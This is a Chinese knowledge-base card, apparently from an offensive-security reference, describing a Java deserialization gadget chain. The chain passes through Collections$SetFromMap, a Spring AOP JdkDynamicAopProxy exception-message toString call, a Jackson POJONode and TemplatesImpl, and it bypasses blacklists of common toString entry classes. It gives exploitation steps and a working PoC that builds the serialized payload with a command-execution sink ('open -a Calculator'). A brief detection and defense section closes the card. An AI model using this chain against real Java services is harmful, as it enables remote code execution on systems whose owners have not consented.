---
id: web-java-deser-spring-aop-exception-message-target-tostring-setfrommap
title: Spring AOP 异常消息隐式 toString 新触发：JdkDynamicAopProxy.invokeJoinpointUsingReflection 抛 IllegalArgumentException 后拼接 target，SetFromMap.readObject 的 m.keySet() 强制进入
type: scenario
domain: web
path: web/java/deserialization
technique: spring-aop-exception-message-target-tostring-setfrommap
tags:
- java
- deserialization
- spring
- aop
- tostring
- jdk-proxy
- setfrommap
- jackson
- templatesimpl
- gadget-chain
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1030
  verified_at: '2026-12-10T06:26:43+08:00'
  notes: 已对照原文核对：JdkDynamicAopProxy.invoke 空 chain 路径、invokeJoinpointUsingReflection 的 AopInvocationException 消息拼接 target、代理 target 不实现接口导致 IllegalArgumentException、SetFromMap.readObject 调 m.keySet()、POJONode+Templates 内层代理 PoC 及调用栈（AopUtils.java:344/JdkDynamicAopProxy.java:208/BeanPropertyWriter.serializeAsField）均与原文一致；1 图确认弹计算器栈。原文未声明 CVE，卡内 cve 为空正确。PoC 未实机复跑
url: /docs/web/java/deserialization/web-java-deser-spring-aop-exception-message-target-tostring-setfrommap/
draft: false
kb_aliases:
- Spring-AOP toString 新触发
- Collections$SetFromMap 触发链
- invokeJoinpointUsingReflection 异常拼接
- AOP configuration seems to be invalid toString
- 黑名单封禁 toString 入口绕过
- JdkDynamicAopProxy 非接口实现 target
---

## 一句话结论

常见 toString 入口（`BadAttributeValueExpException`、`XString`、`EventListenerList`、`TextAndMnemonicHashMap`、`HashMap`）被黑名单封禁时，可用 `java.util.Collections$SetFromMap.readObject` 中对 `m.keySet()` 的接口调用把 JDK 代理拖进 `JdkDynamicAopProxy.invoke`；代理 target 故意不实现被代理接口，`AopUtils.invokeJoinpointUsingReflection` 反射调用必然抛出 `IllegalArgumentException`，`AopInvocationException` 构造时把 target 拼进异常消息（`... on target [` + target + `]`），隐式调用 `target.toString()`——target 放 Jackson `POJONode` 即重新接上任意 getter 链（如 TemplatesImpl.getOutputProperties → translet 执行）。

## 原理

- **需要一个新的 toString 调用点**：Jackson 链（POJONode → getter → TemplatesImpl）依赖反序列化阶段有人对攻击者对象调用 `toString()`；当 BAVE/XString/EventListenerList/TextAndMnemonicHashMap/HashMap 等入口类全部被按类名封禁时，需要不出现这些类名也能产生 toString 调用。
- **JdkDynamicAopProxy 的空 chain 路径**：`JdkDynamicAopProxy.invoke` 对 equals/hashCode 有特判（接口未声明时走自身实现），其余方法在 `advised.getInterceptorsAndDynamicInterceptionAdvice` 返回空链时直接 `AopUtils.invokeJoinpointUsingReflection(target, method, args)`，即 `Method.invoke(target, args)`。
- **异常消息拼接 target**：`invokeJoinpointUsingReflection` 捕获 `IllegalArgumentException` 后抛出 `AopInvocationException("AOP configuration seems to be invalid: tried calling method [" + method + "] on target [" + target + "]", ex)`。字符串拼接 `target` 等价 `String.valueOf(target)` → 隐式调用 `target.toString()`。这是"异常处理时拼接可控对象"这一经典模式（同 Dubbo CVE-2021-43297）在 Spring AOP 里的落点。
- **如何稳定制造 IllegalArgumentException**：JDK 动态代理不检查 target 是否实现被代理接口；只要 target（如 POJONode）不实现代理接口（如 Map），反射调用接口方法就抛 `object is not an instance of declaring class`。
- **如何进入 invoke**：`Collections$SetFromMap.readObject` 执行 `s = m.keySet()`；构造时要求传入空 Map，随后反射把 `m` 改成实现 `Map` 接口的代理对象，反序列化时 `m.keySet()` 即进入 `JdkDynamicAopProxy.invoke`。`keySet()` 不是 equals/hashCode，不会被特判短路。
- **接回 getter 链**：外层代理 target 设为 `POJONode(node)`；异常拼接触发 `POJONode.toString()` → Jackson `ObjectWriter.writeValueAsString` → `BeanPropertyWriter.serializeAsField` 反射调用 bean 全部 getter。示例内层再套一个实现 `Templates` 接口、target 为 `TemplatesImpl` 的 JdkDynamicAopProxy 代理：Jackson 调 `getOutputProperties` getter 时经内层代理反射落到 `TemplatesImpl.getOutputProperties()` → `defineTransletClasses` 执行 translet 字节码。
- **绕过价值**：整个序列化流只出现 `Collections$SetFromMap`、JDK `Proxy`、`JdkDynamicAopProxy`/`AdvisedSupport`/`POJONode`，不出现任何传统 toString 入口类名，可穿过按入口类名封禁的黑名单过滤器。

## 触发条件

- classpath 含 spring-aop（`JdkDynamicAopProxy`、`AdvisedSupport`、`AopUtils`）与 Jackson `POJONode`（getter 链）；
- 原生反序列化入口未封禁 `java.util.Collections$SetFromMap`、JDK 动态代理、Spring AOP 类与 `POJONode`（黑名单通常只覆盖传统 toString 入口）；
- 攻击者可控制 `SetFromMap.m` 与代理 target；
- sink 侧存在可执行的 getter（`TemplatesImpl` 或 JDBC/JNDI 等任意 getter sink），JDK 版本允许反射写 `TemplatesImpl` 字段（高版本需模块绕过）。

## 利用步骤

1. 构造 getter sink：`TemplatesImpl` 填入 Javassist 生成的 translet 字节码；Jackson 链通常先移除 `BaseJsonNode.writeReplace` 防止序列化期提前触发。
2. 内层代理：`AdvisedSupport.setTarget(templatesImpl)` → 构造 `JdkDynamicAopProxy` handler → `Proxy` 实现 `Templates` 接口得到 templateProxy；`POJONode node = new POJONode(templateProxy)`。
3. 外层代理：`AdvisedSupport.setTarget(node)` → `JdkDynamicAopProxy` handler → `Proxy` 实现 `Map` 接口得到 mapProxy。
4. 反射构造 `Collections$SetFromMap`（构造器传 `Collections.EMPTY_MAP`），把字段 `m` 置为 mapProxy。
5. 原生序列化并发送该 SetFromMap；目标 readObject → `m.keySet()` → JdkDynamicAopProxy.invoke → 反射异常 → AopInvocationException 拼接 target(POJONode) → toString → Jackson getter → 内层代理 → `TemplatesImpl.getOutputProperties` → 命令执行。

## PoC

```java
// 1) TemplatesImpl translet（略）；内层代理实现 Templates 接口
POJONode node = new POJONode(makeJdkDynamicAopProxy(makeTemplatesImpl("open -a Calculator"),
                                                   new Class[]{Templates.class}));
// 2) 外层：SetFromMap.readObject 调 m.keySet()，target=POJONode 不实现 Map → 异常拼接 toString
Map m = (Map) makeJdkDynamicAopProxy(node, new Class[]{Map.class});
Constructor<?> c = Class.forName("java.util.Collections$SetFromMap").getDeclaredConstructors()[0];
c.setAccessible(true);
Object map = c.newInstance(Collections.EMPTY_MAP);
setFieldValue(map, "m", m);
ser(map);   // readObject → m.keySet() → JdkDynamicAopProxy.invoke → invokeJoinpointUsingReflection

static Object makeJdkDynamicAopProxy(Object o, Class[] interfaces) throws Exception {
    AdvisedSupport advisedSupport = new AdvisedSupport();
    advisedSupport.setTarget(o);
    Constructor<?> ctor = Class.forName("org.springframework.aop.framework.JdkDynamicAopProxy")
            .getConstructor(AdvisedSupport.class);
    ctor.setAccessible(true);
    return Proxy.newProxyInstance(ClassLoader.getSystemClassLoader(), interfaces,
                                  (InvocationHandler) ctor.newInstance(advisedSupport));
}
```

调用栈要点（原文验证可弹计算器）：`SetFromMap.readObject → m.keySet → JdkDynamicAopProxy.invoke → AopUtils.invokeJoinpointUsingReflection(AopUtils.java:344) → AopInvocationException 消息拼接 → POJONode.toString → Jackson serializerAsField → 内层代理 → AbstractTranslet.postInitialization / TemplatesImpl.getOutputProperties`。

## 变体与关联

- 触发源换形：任何 `readObject` 中对可控对象发起"非 equals/hashCode 的接口方法调用"的类都可替代 `Collections$SetFromMap`（原文指出还有其他利用类）。
- 同类"异常消息拼接 toString"：Dubbo CVE-2021-43297（异常处理中字符串拼接隐式 toString），见 web-java-deser-hessian-dubbo-getinvoker-exception-arg-tostring-rce；本卡是其 Spring AOP 落点。
- 与现有 Spring AOP 卡的区别：web-java-deser-spring-aop-exposeinvocation-arbitrary-noarg-method / web-java-deser-spring-aop-jdk17-templatesimpl-chain 解决"advice 链与触发入口"，本卡解决"传统 toString 入口被黑名单封禁后如何仍获得 toString 调用点"。
- 注意事项：若被代理接口声明了 equals/hashCode，JdkDynamicAopProxy 会走自身特判而不进入反射异常路径，需换非 equals/hashCode 的接口方法（如 Map.keySet）。
- 内层代理并非必需：只要外层异常拼接的 target 本身是能触发 getter 的对象即可；示例用内层代理是为了把 TemplatesImpl 包成可序列化字段状态，并减少 Jackson 直接序列化 TemplatesImpl 的兼容问题。

## 检测与防御

- 检测：反序列化流中出现 `java.util.Collections$SetFromMap`、`java.lang.reflect.Proxy`、`JdkDynamicAopProxy`、`AdvisedSupport`、`POJONode` 组合；日志/异常中出现 `AOP configuration seems to be invalid` 或 `object is not an instance of declaring class`；随后 `TemplatesImpl` 动态类定义或外部 JDBC/JNDI 连接。
- 防御：JEP 290 ObjectInputFilter 白名单化，拒绝 `Collections$SetFromMap`、动态代理类、Spring AOP 与 `TemplatesImpl`；不要只按传统 toString 入口类名做黑名单；移除业务不需要的 spring-aop/jackson 依赖，监控异常日志中的 AOP 配置错误。
